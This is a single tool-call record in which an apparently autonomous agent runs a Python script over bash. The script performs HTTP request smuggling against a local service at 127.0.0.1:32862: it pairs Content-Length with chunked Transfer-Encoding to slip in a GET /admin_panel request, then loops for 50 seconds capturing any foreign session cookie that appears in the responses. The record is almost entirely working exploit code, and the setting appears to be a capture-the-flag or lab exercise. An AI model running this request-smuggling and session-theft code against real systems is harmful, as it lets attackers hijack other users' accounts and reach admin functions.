# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\ndef poison():\n    inner='GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nConnection: keep-alive\\r\\n\\r\\n'\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    try:\n        s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n        s.sendall(data)\n        s.settimeout(6); buf=b''\n        try:\n            while True:\n                c=s.recv(4096)\n                if not c: break\n                buf+=c\n        except socket.timeout: pass\n        s.close()\n        return buf\n    except Exception:\n        return b''\nstart=time.time()\nwhile time.time()-start\u003c50:\n    b=poison()\n    if b:\n        for m in re.finditer(rb'Set-Cookie: session=([^;\\r\\n]+)', b):\n            v=m.group(1)\n            if v!=COOKIE.encode():\n                print('FOREIGN COOKIE:',v)\n                open('/tmp/hrs_foreign.bin','wb').write(b)\n                raise SystemExit\nprint('no foreign cookie in window')\nEOF"},"identifier":"listen_admin_bot_50s"}
```

